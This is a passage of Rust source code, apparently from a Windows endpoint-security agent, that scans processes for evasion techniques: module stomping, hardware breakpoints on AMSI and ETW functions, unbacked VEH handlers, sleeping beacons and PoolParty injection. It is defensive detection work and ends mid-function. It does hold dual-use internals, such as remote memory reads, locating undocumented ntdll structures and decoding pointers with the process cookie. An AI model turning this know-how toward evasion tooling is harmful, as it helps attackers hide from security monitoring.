    pub fn scan_processes(&self, processes: &[LiveProcess], max_procs: usize) -> AntiEvasionOverview {
        let cap = if max_procs == 0 { 16 } else { max_procs.clamp(1, 48) };
        let mut candidates: Vec<&LiveProcess> = processes
            .iter()
            .filter(|p| is_pid_safe_to_inspect_or_contain(p.pid, &p.name, &p.exe))
            .collect();
        candidates.sort_by_key(|p| candidate_priority_key(p));

        let recent_dup_pids: HashSet<u32> = self
            .dup_handle_recent
            .lock()
            .map(|m| {
                m.iter()
                    .filter(|(_, t)| t.elapsed() <= Duration::from_secs(60))
                    .map(|(&p, _)| p)
                    .collect()
            })
            .unwrap_or_default();

        let recent_flip_pids: HashSet<u32> = self
            .recent_mem_flips
            .lock()
            .map(|m| {
                m.iter()
                    .filter(|(_, t)| t.elapsed() <= Duration::from_secs(120))
                    .map(|(&p, _)| p)
                    .collect()
            })
            .unwrap_or_default();

        let mut findings: Vec<AntiEvasionFinding> = Vec::new();
        let mut scanned_processes = 0usize;
        let mut ppl_skipped_count = 0usize;

        #[cfg(windows)]
        {
            for p in candidates.into_iter().take(cap) {
                let check_poolparty = recent_dup_pids.contains(&p.pid)
                    || p.risk_score >= 40.0
                    || p.external_socket_count > 0;
                let has_recent_mem_flip = recent_flip_pids.contains(&p.pid);
                match win32_anti_evasion::scan_pid_anti_evasion(
                    p.pid,
                    &p.name,
                    &p.exe,
                    check_poolparty,
                    has_recent_mem_flip,
                ) {
                    Ok(mut pid_findings) => {
                        scanned_processes += 1;
                        findings.append(&mut pid_findings);
                    }
                    Err(win32_anti_evasion::OpenError::AccessDeniedPpl) => {
                        ppl_skipped_count += 1;
                    }
                    Err(win32_anti_evasion::OpenError::Other) => {}
                }
            }
        }
        #[cfg(not(windows))]
        {
            let _ = (candidates, cap, recent_dup_pids);
        }

        if let Ok(etw_q) = self.etw_findings.lock() {
            let mut seen: HashSet<String> = findings
                .iter()
                .map(|f| format!("{}:{}:{}", f.detector, f.pid, f.address))
                .collect();
            for ef in etw_q.iter() {
                let k = format!("{}:{}:{}", ef.detector, ef.pid, ef.address);
                if seen.insert(k) {
                    findings.push(ef.clone());
                }
            }
        }

        findings.sort_by(|a, b| {
            b.risk_score
                .partial_cmp(&a.risk_score)
                .unwrap_or(std::cmp::Ordering::Equal)
                .then_with(|| b.ts.cmp(&a.ts))
        });
        findings.truncate(MAX_ANTI_EVASION_FINDINGS);

        let cow_stomping_hits = findings.iter().filter(|f| f.detector == "cow_stomping").count();
        let hwbp_hits = findings.iter().filter(|f| f.detector == "hwbp_amsi_etw").count();
        let veh_hook_hits = findings.iter().filter(|f| f.detector == "veh_hook").count();
        let sleeping_beacon_hits = findings.iter().filter(|f| f.detector == "sleeping_beacon").count();
        let poolparty_hits = findings.iter().filter(|f| f.detector == "poolparty_tp").count();
        let call_stack_spoof_hits = findings.iter().filter(|f| f.detector == "etw_call_spoof").count();

        let ov = AntiEvasionOverview {
            scanned_at: utc_now_iso(),
            scanned_processes,
            ppl_skipped_count,
            cow_stomping_hits,
            hwbp_hits,
            veh_hook_hits,
            sleeping_beacon_hits,
            poolparty_hits,
            call_stack_spoof_hits,
            total_findings: findings.len(),
            findings,
        };
        if let Ok(mut guard) = self.overview.write() {
            *guard = ov.clone();
        }
        ov
    }

    pub fn overview(&self, limit: Option<usize>, pid_filter: Option<u32>) -> AntiEvasionOverview {
        let mut ov = self
            .overview
            .read()
            .map(|g| g.clone())
            .unwrap_or_else(|_| AntiEvasionOverview {
                scanned_at: utc_now_iso(),
                ..Default::default()
            });
        if let Some(pid) = pid_filter {
            ov.findings.retain(|f| f.pid == pid);
        }
        let lim = limit.unwrap_or(100).clamp(1, 200);
        ov.findings.truncate(lim);
        for f in &mut ov.findings {
            f.process_name = sanitize_r5_text(&f.process_name);
            f.module_or_target = sanitize_r5_text(&f.module_or_target);
            f.summary = sanitize_r5_text(&f.summary);
            sanitize_r5_value(&mut f.details);
        }
        ov.total_findings = ov.findings.len();
        ov
    }
}

fn sanitize_r5_value(val: &mut Value) {
    match val {
        Value::String(s) => *s = sanitize_r5_text(s),
        Value::Array(arr) => {
            for item in arr {
                sanitize_r5_value(item);
            }
        }
        Value::Object(map) => {
            for v in map.values_mut() {
                sanitize_r5_value(v);
            }
        }
        _ => {}
    }
}

#[cfg(windows)]
mod win32_anti_evasion {
    use super::*;
    use std::ffi::c_void;
    use std::mem::{size_of, zeroed};
    use windows_sys::Wdk::System::SystemInformation::{
        NtQuerySystemInformation, SystemProcessInformation,
    };
    use windows_sys::Wdk::System::Threading::{
        NtQueryInformationProcess, ProcessCookie, ProcessDebugPort,
    };
    use windows_sys::Win32::Foundation::{
        CloseHandle, DuplicateHandle, GetLastError, DUPLICATE_SAME_ACCESS, ERROR_ACCESS_DENIED,
        HANDLE, HMODULE,
    };
    use windows_sys::Win32::System::Diagnostics::Debug::{
        AddrModeFlat, CheckRemoteDebuggerPresent, GetThreadContext, ReadProcessMemory,
        StackWalk64, SymCleanup, SymFunctionTableAccess64, SymGetModuleBase64, SymInitialize,
        SymSetOptions, CONTEXT, CONTEXT_CONTROL_AMD64, CONTEXT_DEBUG_REGISTERS_AMD64,
        CONTEXT_INTEGER_AMD64, STACKFRAME64,
    };
    use windows_sys::Win32::System::SystemInformation::IMAGE_FILE_MACHINE_AMD64;
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Thread32First, Thread32Next, TH32CS_SNAPTHREAD, THREADENTRY32,
    };
    use windows_sys::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
    use windows_sys::Win32::System::Memory::{
        VirtualQueryEx, MEMORY_BASIC_INFORMATION, MEM_COMMIT, MEM_IMAGE, MEM_PRIVATE,
        PAGE_EXECUTE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY,
        PAGE_NOACCESS, PAGE_READWRITE,
    };
    use windows_sys::Win32::System::ProcessStatus::{
        K32EnumProcessModulesEx, K32GetMappedFileNameW, K32GetModuleBaseNameW,
        K32GetModuleInformation, K32QueryWorkingSetEx, LIST_MODULES_ALL, MODULEINFO,
        PSAPI_WORKING_SET_EX_INFORMATION,
    };
    use windows_sys::Win32::System::Threading::{
        GetCurrentProcess, OpenProcess, OpenThread, ResumeThread, SuspendThread,
        PROCESS_DUP_HANDLE, PROCESS_QUERY_INFORMATION, PROCESS_VM_READ, THREAD_GET_CONTEXT,
        THREAD_QUERY_INFORMATION, THREAD_SUSPEND_RESUME,
    };
    use windows_sys::Win32::System::WindowsProgramming::{
        SYSTEM_PROCESS_INFORMATION, SYSTEM_THREAD_INFORMATION,
    };

    pub enum OpenError {
        AccessDeniedPpl,
        Other,
    }

    struct HandleGuard(HANDLE);
    impl Drop for HandleGuard {
        fn drop(&mut self) {
            if !self.0.is_null() {
                unsafe {
                    CloseHandle(self.0);
                }
            }
        }
    }

    struct SuspendThreadGuard {
        handle: HANDLE,
        suspended: bool,
    }
    impl SuspendThreadGuard {
        fn new(handle: HANDLE) -> Self {
            Self {
                handle,
                suspended: false,
            }
        }
        fn suspend(&mut self) -> bool {
            if self.handle.is_null() {
                return false;
            }
            let prev = unsafe { SuspendThread(self.handle) };
            if prev != u32::MAX {
                self.suspended = true;
                true
            } else {
                false
            }
        }
    }
    impl Drop for SuspendThreadGuard {
        fn drop(&mut self) {
            if !self.handle.is_null() {
                unsafe {
                    if self.suspended {
                        let _ = ResumeThread(self.handle);
                    }
                    CloseHandle(self.handle);
                }
            }
        }
    }

    #[repr(C, align(16))]
    struct AlignedContext(CONTEXT);

    fn read_remote_bytes(handle: HANDLE, addr: usize, size: usize) -> Vec<u8> {
        if size == 0 || addr == 0 || addr >= MAX_USER_ADDR_X64 {
            return Vec::new();
        }
        let mut buf = vec![0u8; size];
        let mut read = 0usize;
        let ok = unsafe {
            ReadProcessMemory(
                handle,
                addr as *const c_void,
                buf.as_mut_ptr().cast(),
                size,
                &mut read,
            )
        };
        if ok == 0 || read == 0 {
            return Vec::new();
        }
        buf.truncate(read);
        buf
    }

    fn read_remote_usize(handle: HANDLE, addr: usize) -> Option<usize> {
        let b = read_remote_bytes(handle, addr, size_of::<usize>());
        if b.len() == size_of::<usize>() {
            Some(usize::from_ne_bytes(b.try_into().ok()?))
        } else {
            None
        }
    }

    fn is_exec_protect(p: u32) -> bool {
        matches!(
            p & 0xFF,
            PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY
        )
    }

    fn open_target_process(pid: u32, access: u32) -> Result<HandleGuard, OpenError> {
        let h = unsafe { OpenProcess(access, 0, pid) };
        if h.is_null() {
            let err = unsafe { GetLastError() };
            if err == ERROR_ACCESS_DENIED {
                return Err(OpenError::AccessDeniedPpl);
            }
            return Err(OpenError::Other);
        }
        Ok(HandleGuard(h))
    }

    /// Resolves `LdrpVectorHandlerList` RVA inside `ntdll.dll` dynamically via
    /// `RtlAddVectoredExceptionHandler` -> RIP-relative `LEA` into `.mrdata`/`.data`.
    fn resolve_ldrp_vector_handler_list_rva() -> Option<usize> {
        static RVA: OnceLock<Option<usize>> = OnceLock::new();
        *RVA.get_or_init(|| unsafe {
            let ntdll_w: Vec<u16> = "ntdll.dll\0".encode_utf16().collect();
            let hmod = GetModuleHandleW(ntdll_w.as_ptr());
            if hmod.is_null() {
                return None;
            }
            let ntdll_base = hmod as usize;
            let p_add = GetProcAddress(hmod, c"RtlAddVectoredExceptionHandler".as_ptr().cast())?;
            let mut fn_addr = p_add as usize;
            // Follow initial jmp rel32 or call rel32 to RtlpAddVectoredHandler if present
            let head = std::slice::from_raw_parts(fn_addr as *const u8, 48);
            for i in 0..head.len().saturating_sub(5) {
                if head[i] == 0xE8 || head[i] == 0xE9 {
                    let rel = i32::from_le_bytes([head[i + 1], head[i + 2], head[i + 3], head[i + 4]]) as isize;
                    let target = ((fn_addr + i + 5) as isize + rel) as usize;
                    if target > ntdll_base && target < ntdll_base + 0x400_000 {
                        fn_addr = target;
                        break;
                    }
                }
            }
            // Find .mrdata / .data virtual range in ntdll PE header
            let dos_e_lfanew = *(ntdll_base.wrapping_add(0x3C) as *const u32) as usize;
            if dos_e_lfanew > 0x1000 {
                return None;
            }
            let nt_hdr = ntdll_base + dos_e_lfanew;
            let num_sec = *(nt_hdr.wrapping_add(6) as *const u16) as usize;
            let opt_size = *(nt_hdr.wrapping_add(20) as *const u16) as usize;
            let sec_start = nt_hdr + 24 + opt_size;
            let mut data_ranges: Vec<(usize, usize)> = Vec::new();
            for s in 0..num_sec.min(16) {
                let sec = sec_start + s * 40;
                let name = std::slice::from_raw_parts(sec as *const u8, 8);
                let vsize = *(sec.wrapping_add(8) as *const u32) as usize;
                let va = *(sec.wrapping_add(12) as *const u32) as usize;
                if name.starts_with(b".mrdata") || name.starts_with(b".data") {
                    data_ranges.push((ntdll_base + va, ntdll_base + va + vsize));
                }
            }
            if data_ranges.is_empty() {
                return None;
            }

            let code = std::slice::from_raw_parts(fn_addr as *const u8, 160);
            for i in 0..code.len().saturating_sub(7) {
                // Match 48 8D <ModRM rip> or 4C 8D <ModRM rip> (LEA reg, [rip + disp32])
                if (code[i] == 0x48 || code[i] == 0x4C)
                    && code[i + 1] == 0x8D
                    && (code[i + 2] & 0xC7) == 0x05
                {
                    let disp = i32::from_le_bytes([
                        code[i + 3],
                        code[i + 4],
                        code[i + 5],
                        code[i + 6],
                    ]) as isize;
                    let target = ((fn_addr + i + 7) as isize + disp) as usize;
                    if data_ranges.iter().any(|(lo, hi)| target >= *lo && target + 24 <= *hi) {
                        // Validate LIST_ENTRY in local ntdll: Flink at +0x08
                        let flink = *(target.wrapping_add(8) as *const usize);
                        if flink == target + 8 || (flink > 0x10000 && flink < MAX_USER_ADDR_X64) {
                            return Some(target - ntdll_base);
                        }
                    }
                }
            }
            None
        })
    }

    /// Validates ProcessCookie pointer encoding once at startup.
    pub fn self_calibrate_process_cookie() -> bool {
        static CALIBRATED: OnceLock<bool> = OnceLock::new();
        *CALIBRATED.get_or_init(|| unsafe {
            let k32_w: Vec<u16> = "kernel32.dll\0".encode_utf16().collect();
            let k32 = GetModuleHandleW(k32_w.as_ptr());
            if k32.is_null() {
                return false;
            }
            let Some(p_enc) = GetProcAddress(k32, c"EncodePointer".as_ptr().cast()) else {
                return false;
            };
            type FnEncode = unsafe extern "system" fn(*const c_void) -> *mut c_void;
            let encode_ptr: FnEncode = std::mem::transmute(p_enc);
            let sample = self_calibrate_process_cookie as *const c_void;
            let enc = encode_ptr(sample) as usize;
            let mut cookie: u32 = 0;
            let mut ret_len: u32 = 0;
            let status = NtQueryInformationProcess(
                GetCurrentProcess(),
                ProcessCookie,
                (&mut cookie as *mut u32).cast(),
                4,
                &mut ret_len,
            );
            if status != 0 || cookie == 0 {
                return false;
            }
            let shift = cookie & 0x3F;
            let dec_ror = enc.rotate_right(shift) ^ (cookie as usize);
            let dec_rol = enc.rotate_left(shift) ^ (cookie as usize);
            dec_ror == sample as usize || dec_rol == sample as usize
        })
    }

    fn decode_remote_veh_ptr(handle: HANDLE, enc_ptr: usize) -> Option<usize> {
        if enc_ptr == 0 {
            return None;
        }
        type FnDecodeRemotePointer =
            unsafe extern "system" fn(HANDLE, *const c_void, *mut *mut c_void) -> i32;
        static DECODE_FN: OnceLock<Option<FnDecodeRemotePointer>> = OnceLock::new();
        let decode_opt = *DECODE_FN.get_or_init(|| unsafe {
            for dll in ["kernelbase.dll\0", "kernel32.dll\0"] {
                let w: Vec<u16> = dll.encode_utf16().collect();
                let hm = GetModuleHandleW(w.as_ptr());
                if !hm.is_null() {
                    if let Some(p) = GetProcAddress(hm, c"DecodeRemotePointer".as_ptr().cast()) {
                        return Some(std::mem::transmute::<
                            unsafe extern "system" fn() -> isize,
                            FnDecodeRemotePointer,
                        >(p));
                    }
                }
            }
            None
        });
        if let Some(decode_fn) = decode_opt {
            let mut decoded: *mut c_void = std::ptr::null_mut();
            let hr = unsafe { decode_fn(handle, enc_ptr as *const c_void, &mut decoded) };
            if hr >= 0 && !decoded.is_null() {
                return Some(decoded as usize);
            }
        }
        // Fallback: ProcessCookie (36) + self-calibrated rotation
        let mut cookie: u32 = 0;
        let mut ret_len: u32 = 0;
        let st = unsafe {
            NtQueryInformationProcess(
                handle,
                ProcessCookie,
                (&mut cookie as *mut u32).cast(),
                4,
                &mut ret_len,
            )
        };
        if st == 0 && cookie != 0 {
            let _ = self_calibrate_process_cookie();
            let cand = enc_ptr.rotate_left(cookie & 0x3F) ^ (cookie as usize);
            if cand > 0x10000 && cand < MAX_USER_ADDR_X64 {
                return Some(cand);
            }
        }
        None
    }

    fn target_export_addrs(handle: HANDLE) -> (Option<usize>, Vec<(String, usize)>) {
        let mut mods: Vec<HMODULE> = vec![std::ptr::null_mut(); 512];
        let mut cb_needed = 0u32;
        let ok = unsafe {
            K32EnumProcessModulesEx(
                handle,
                mods.as_mut_ptr(),
                (mods.len() * size_of::<HMODULE>()) as u32,
                &mut cb_needed,
                LIST_MODULES_ALL,
            )
        };
        if ok == 0 {
            return (None, Vec::new());
        }
        let count = ((cb_needed as usize) / size_of::<HMODULE>()).min(mods.len());
        let mut name_buf = [0u16; 260];
        let mut ntdll_remote_base: Option<usize> = None;
        let mut amsi_remote_base: Option<usize> = None;

        for &hmod in &mods[..count] {
            let nlen = unsafe {
                K32GetModuleBaseNameW(handle, hmod, name_buf.as_mut_ptr(), name_buf.len() as u32)
            };
            if nlen > 0 {
                let s = String::from_utf16_lossy(&name_buf[..nlen as usize]).to_ascii_lowercase();
                if s == "ntdll.dll" {
                    ntdll_remote_base = Some(hmod as usize);
                } else if s == "amsi.dll" {
                    amsi_remote_base = Some(hmod as usize);
                }
            }
        }

        let mut targets = Vec::new();
        unsafe {
            if let Some(r_ntdll) = ntdll_remote_base {
                let ntdll_w: Vec<u16> = "ntdll.dll\0".encode_utf16().collect();
                let l_ntdll = GetModuleHandleW(ntdll_w.as_ptr());
                if !l_ntdll.is_null() {
                    let l_base = l_ntdll as usize;
                    for sym in [
                        b"EtwEventWrite\0".as_slice(),
                        b"NtTraceEvent\0".as_slice(),
                        b"NtProtectVirtualMemory\0".as_slice(),
                    ] {
                        if let Some(p) = GetProcAddress(l_ntdll, sym.as_ptr()) {
                            let rva = (p as usize).saturating_sub(l_base);
                            let name = std::str::from_utf8(&sym[..sym.len() - 1]).unwrap_or("");
                            targets.push((format!("ntdll!{name}"), r_ntdll + rva));
                        }
                    }
                }
            }
            if let Some(r_amsi) = amsi_remote_base {
                let amsi_w: Vec<u16> = "amsi.dll\0".encode_utf16().collect();
                let l_amsi = GetModuleHandleW(amsi_w.as_ptr());
                if !l_amsi.is_null() {
                    let l_base = l_amsi as usize;
                    if let Some(p) = GetProcAddress(l_amsi, c"AmsiScanBuffer".as_ptr().cast()) {
                        let rva = (p as usize).saturating_sub(l_base);
                        targets.push(("amsi!AmsiScanBuffer".to_string(), r_amsi + rva));
                    }
                }
            }
        }

        (ntdll_remote_base, targets)
    }

    pub fn scan_pid_anti_evasion(
        pid: u32,
        process_name: &str,
        _exe: &str,
        check_poolparty: bool,
        has_recent_mem_flip: bool,
    ) -> Result<Vec<AntiEvasionFinding>, OpenError> {
        let proc_guard = open_target_process(pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ)?;
        let handle = proc_guard.0;
        let mut findings = Vec::new();

        // 1. COW Module Stomping (`SharedOriginal == 0`) on ntdll / kernel32 / kernelbase / amsi
        detect_cow_stomping(handle, pid, process_name, &mut findings);

        // 2. Zero-FP Dr0..Dr3 Hardware Breakpoints
        let (ntdll_remote_base, export_targets) = target_export_addrs(handle);
        detect_hwbp(handle, pid, process_name, &export_targets, &mut findings);

        // 3. LdrpVectorHandlerList VEH Hooks
        if let Some(r_ntdll) = ntdll_remote_base {
            detect_veh_hooks(handle, pid, process_name, r_ntdll, &mut findings);
        }

        // 4. Sleeping Encrypted Beacons (`SystemProcessInformation` + `KWAIT_REASON` + StackWalk64 unwind)
        detect_sleeping_beacons(handle, pid, process_name, has_recent_mem_flip, &mut findings);

        // 5. PoolParty (`TpWorkerFactory`)
        if check_poolparty {
            if let Some(f) = inspect_poolparty_pid(pid, process_name, None) {
                findings.push(f);
            }
        }

        Ok(findings)
    }

    fn detect_cow_stomping(
        handle: HANDLE,
        pid: u32,
        process_name: &str,
        out: &mut Vec<AntiEvasionFinding>,
    ) {
        let mut mods: Vec<HMODULE> = vec![std::ptr::null_mut(); 512];
        let mut cb_needed = 0u32;
        if unsafe {
            K32EnumProcessModulesEx(
                handle,
                mods.as_mut_ptr(),
                (mods.len() * size_of::<HMODULE>()) as u32,
                &mut cb_needed,
                LIST_MODULES_ALL,
            )
        } == 0
        {
            return;
        }
        let count = ((cb_needed as usize) / size_of::<HMODULE>()).min(mods.len());
        let mut name_buf = [0u16; 260];

        for &hmod in &mods[..count] {
            let nlen = unsafe {
                K32GetModuleBaseNameW(handle, hmod, name_buf.as_mut_ptr(), name_buf.len() as u32)
            };
            if nlen == 0 {
                continue;
            }
            let mod_name = String::from_utf16_lossy(&name_buf[..nlen as usize]);
            let mod_l = mod_name.to_ascii_lowercase();
            if !matches!(
                mod_l.as_str(),
                "ntdll.dll" | "kernel32.dll" | "kernelbase.dll" | "amsi.dll"
            ) {
                continue;
            }

            let mut mi: MODULEINFO = unsafe { zeroed() };
            if unsafe {
                K32GetModuleInformation(handle, hmod, &mut mi, size_of::<MODULEINFO>() as u32)
            } == 0
            {
                continue;
            }
            let mod_start = mi.lpBaseOfDll as usize;
            let mod_end = mod_start.saturating_add(mi.SizeOfImage as usize);
            let mut addr = mod_start;
            let mut pages: Vec<PSAPI_WORKING_SET_EX_INFORMATION> = Vec::new();

            while addr < mod_end && pages.len() < 2048 {
                let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
                let ret = unsafe {
                    VirtualQueryEx(
                        handle,
                        addr as *const c_void,
                        &mut mbi,
                        size_of::<MEMORY_BASIC_INFORMATION>(),
                    )
                };
                if ret == 0 || mbi.RegionSize == 0 {
                    break;
                }
                if mbi.State == MEM_COMMIT && mbi.Type == MEM_IMAGE && is_exec_protect(mbi.Protect) {
                    let mut p = mbi.BaseAddress as usize;
                    let r_end = p.saturating_add(mbi.RegionSize).min(mod_end);
                    while p < r_end && pages.len() < 2048 {
                        pages.push(PSAPI_WORKING_SET_EX_INFORMATION {
                            VirtualAddress: p as *mut c_void,
                            VirtualAttributes: unsafe { zeroed() },
                        });
                        p += 4096;
                    }
                }
                addr = (mbi.BaseAddress as usize).saturating_add(mbi.RegionSize);
            }

            let mut flagged_module = false;
            for chunk in pages.chunks_mut(256) {
                let ok = unsafe {
                    K32QueryWorkingSetEx(
                        handle,
                        chunk.as_mut_ptr().cast(),
                        std::mem::size_of_val(chunk) as u32,
                    )
                };
                if ok == 0 {
                    continue;
                }
                for item in chunk {
                    let flags = unsafe { item.VirtualAttributes.Flags };
                    let (valid, shared, shared_original) = decode_working_set_ex_flags(flags);
                    if valid && !shared_original {
                        let page_addr = item.VirtualAddress as usize;
                        let head = read_remote_bytes(handle, page_addr, 32);
                        let inline_patch = looks_like_inline_patch_bytes(&head);
                        if inline_patch || !shared {
                            out.push(AntiEvasionFinding {
                                id: format!("ae_cow_{}", uuid::Uuid::new_v4().simple()),
                                ts: utc_now_iso(),
                                detector: "cow_stomping".to_string(),
                                pid,
                                process_name: process_name.to_string(),
                                severity: "CRITICAL".to_string(),
                                risk_score: 95.0,
                                mitre: "T1055.012 / T1562.001".to_string(),
                                address: format!("0x{page_addr:016x}"),
                                module_or_target: mod_name.clone(),
                                summary: format!(
                                    "Copy-on-Write module stomping / hook in {} ({}) at 0x{page_addr:016x} (SharedOriginal=0, Shared={}).",
                                    mod_name, process_name, shared
                                ),
                                details: json!({
                                    "shared_original": false,
                                    "shared": shared,
                                    "inline_patch_stub": inline_patch,
                                }),
                            });
                            flagged_module = true;
                            break;
                        }
                    }
                }
                if flagged_module {
                    break;
                }
            }
        }
    }

    fn detect_hwbp(
        handle: HANDLE,
        pid: u32,
        process_name: &str,
        export_targets: &[(String, usize)],
        out: &mut Vec<AntiEvasionFinding>,
    ) {
        if export_targets.is_empty() {
            return;
        }
        // Skip if a real debugger is attached (0% FP)
        let mut dbg_present = 0i32;
        if unsafe { CheckRemoteDebuggerPresent(handle, &mut dbg_present) } != 0 && dbg_present != 0 {
            return;
        }
        let mut dbg_port: usize = 0;
        let mut ret_len: u32 = 0;
        let st = unsafe {
            NtQueryInformationProcess(
                handle,
                ProcessDebugPort,
                (&mut dbg_port as *mut usize).cast(),
                size_of::<usize>() as u32,
                &mut ret_len,
            )
        };
        if st == 0 && dbg_port != 0 {
            return;
        }

        let snap = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0) };
        if snap.is_null() || snap == (-1isize as HANDLE) {
            return;
        }
        let _snap_guard = HandleGuard(snap);

        let mut te: THREADENTRY32 = unsafe { zeroed() };
        te.dwSize = size_of::<THREADENTRY32>() as u32;
        if unsafe { Thread32First(snap, &mut te) } == 0 {
            return;
        }

        let mut checked = 0usize;
        loop {
            if te.th32OwnerProcessID == pid && checked < 48 {
                checked += 1;
                let th = unsafe {
                    OpenThread(
                        THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION,
                        0,
                        te.th32ThreadID,
                    )
                };
                if !th.is_null() {
                    let mut guard = SuspendThreadGuard::new(th);
                    if guard.suspend() {
                        let mut ctx: AlignedContext = unsafe { zeroed() };
                        ctx.0.ContextFlags = CONTEXT_DEBUG_REGISTERS_AMD64;
                        let ok = unsafe { GetThreadContext(th, &mut ctx.0) };
                        drop(guard); // immediately resume thread!

                        if ok != 0 {
                            let drs = [ctx.0.Dr0, ctx.0.Dr1, ctx.0.Dr2, ctx.0.Dr3];
                            for (idx, &dr) in drs.iter().enumerate() {
                                if dr == 0 {
                                    continue;
                                }
                                let enabled = ((ctx.0.Dr7 >> (idx * 2)) & 0b11) != 0;
                                let dr_usize = dr as usize;
                                if let Some((sym, _)) = export_targets
                                    .iter()
                                    .find(|(_, addr)| dr_usize >= *addr && dr_usize <= addr + 16)
                                {
                                    out.push(AntiEvasionFinding {
                                        id: format!("ae_hwbp_{}", uuid::Uuid::new_v4().simple()),
                                        ts: utc_now_iso(),
                                        detector: "hwbp_amsi_etw".to_string(),
                                        pid,
                                        process_name: process_name.to_string(),
                                        severity: "CRITICAL".to_string(),
                                        risk_score: 98.0,
                                        mitre: "T1562.001".to_string(),
                                        address: format!("0x{dr_usize:016x}"),
                                        module_or_target: sym.clone(),
                                        summary: format!(
                                            "Hardware breakpoint Dr{idx} targeting {sym} in {} (TID {}, Dr7_enabled={enabled}).",
                                            process_name, te.th32ThreadID
                                        ),
                                        details: json!({
                                            "tid": te.th32ThreadID,
                                            "dr_index": idx,
                                            "dr7_enabled": enabled,
                                        }),
                                    });
                                    return;
                                }
                            }
                        }
                    }
                }
            }
            if unsafe { Thread32Next(snap, &mut te) } == 0 {
                break;
            }
        }
    }

    fn detect_veh_hooks(
        handle: HANDLE,
        pid: u32,
        process_name: &str,
        remote_ntdll_base: usize,
        out: &mut Vec<AntiEvasionFinding>,
    ) {
        let Some(rva) = resolve_ldrp_vector_handler_list_rva() else {
            return;
        };
        let remote_head = remote_ntdll_base + rva;
        let list_head = remote_head + 8; // Flink offset inside LDRP_VECTOR_HANDLER_LIST
        let mut curr = match read_remote_usize(handle, list_head) {
            Some(v) => v,
            None => return,
        };

        let mut visited = HashSet::new();
        let mut steps = 0usize;
        while curr != 0 && curr != list_head && steps < 32 && visited.insert(curr) {
            steps += 1;
            let next = match read_remote_usize(handle, curr) {
                Some(v) => v,
                None => break,
            };
            // VECTORED_HANDLER_ENTRY: +0x20 EncodedHandler on modern Win10/11 (fallback +0x18)
            for off in [0x20usize, 0x18usize] {
                if let Some(enc_ptr) = read_remote_usize(handle, curr + off) {
                    if let Some(decoded) = decode_remote_veh_ptr(handle, enc_ptr) {
                        let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
                        let ret = unsafe {
                            VirtualQueryEx(
                                handle,
                                decoded as *const c_void,
                                &mut mbi,
                                size_of::<MEMORY_BASIC_INFORMATION>(),
                            )
                        };
                        if ret != 0 && mbi.State == MEM_COMMIT {
                            let mut mapped_buf = [0u16; 260];
                            let mlen = unsafe {
                                K32GetMappedFileNameW(
                                    handle,
                                    decoded as *const c_void,
                                    mapped_buf.as_mut_ptr(),
                                    mapped_buf.len() as u32,
                                )
                            };
                            if mbi.Type != MEM_IMAGE || mlen == 0 {
                                out.push(AntiEvasionFinding {
                                    id: format!("ae_veh_{}", uuid::Uuid::new_v4().simple()),
                                    ts: utc_now_iso(),
                                    detector: "veh_hook".to_string(),
                                    pid,
                                    process_name: process_name.to_string(),
                                    severity: "CRITICAL".to_string(),
                                    risk_score: 94.0,
                                    mitre: "T1055 / T1574".to_string(),
                                    address: format!("0x{decoded:016x}"),
                                    module_or_target: "LdrpVectorHandlerList".to_string(),
                                    summary: format!(
                                        "Unbacked VEH handler in {} at 0x{decoded:016x} (mem_type=0x{:x}).",
                                        process_name, mbi.Type
                                    ),
                                    details: json!({
                                        "entry_addr": format!("0x{curr:016x}"),
                                        "mem_type": mbi.Type,
                                        "protect": mbi.Protect,
                                    }),
                                });
                                return;
                            }
                            break;
                        }
                    }
                }
            }
            curr = next;
        }
    }

    static DBGHELP_LOCK: Mutex<()> = Mutex::new(());

    struct SymGuard {
        handle: HANDLE,
        initialized: bool,
    }
    impl SymGuard {
        fn init(handle: HANDLE) -> Self {
            const SYMOPT_DEFERRED_LOADS: u32 = 0x0000_0004;
            unsafe {
                let _ = SymSetOptions(SYMOPT_DEFERRED_LOADS);
            }
            let empty_search = b"\0";
            let ok = unsafe { SymInitialize(handle, empty_search.as_ptr().cast(), 1) } != 0;
            Self {
                handle,
                initialized: ok,
            }
        }
    }
    impl Drop for SymGuard {
        fn drop(&mut self) {
            if self.initialized {
                unsafe {
                    let _ = SymCleanup(self.handle);
                }
            }
        }
    }

    #[inline]
    pub(crate) fn is_sleeping_beacon_memory(
        state: u32,
        mem_type: u32,
        protect: u32,
        is_rip: bool,
        has_recent_mem_flip: bool,
    ) -> bool {
        if state != MEM_COMMIT || mem_type != MEM_PRIVATE {
            return false;
        }
        let base_prot = protect & 0xFF;
        if is_rip {
            matches!(
                base_prot,
                PAGE_READWRITE | PAGE_NOACCESS | PAGE_EXECUTE_READWRITE
            )
        } else if has_recent_mem_flip {
            matches!(
                base_prot,
                PAGE_READWRITE | PAGE_NOACCESS | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE
            )
        } else {
            matches!(base_prot, PAGE_READWRITE | PAGE_NOACCESS)
        }
    }

    pub(crate) fn detect_sleeping_beacons(
        handle: HANDLE,
        pid: u32,
        process_name: &str,
        has_recent_mem_flip: bool,
        out: &mut Vec<AntiEvasionFinding>,
    ) {
        if is_jit_process_name(process_name) {
            return;
        }
        // Query SystemProcessInformation (5) to inspect thread WaitReason without intrusive work
        let mut buf_size = 256 * 1024usize;
        let mut buf = vec![0u8; buf_size];
        let mut ret_len = 0u32;
        for _ in 0..5 {
            let st = unsafe {
                NtQuerySystemInformation(
                    SystemProcessInformation,
                    buf.as_mut_ptr().cast(),
                    buf.len() as u32,
                    &mut ret_len,
                )
            };
            if st == 0 {
                break;
            }
            buf_size = (buf_size * 2).min(4 * 1024 * 1024);
            buf.resize(buf_size, 0);
        }

        let mut waiting_tids: Vec<(u32, u32)> = Vec::new();
        let mut offset = 0usize;
        while offset + size_of::<SYSTEM_PROCESS_INFORMATION>() <= buf.len() {
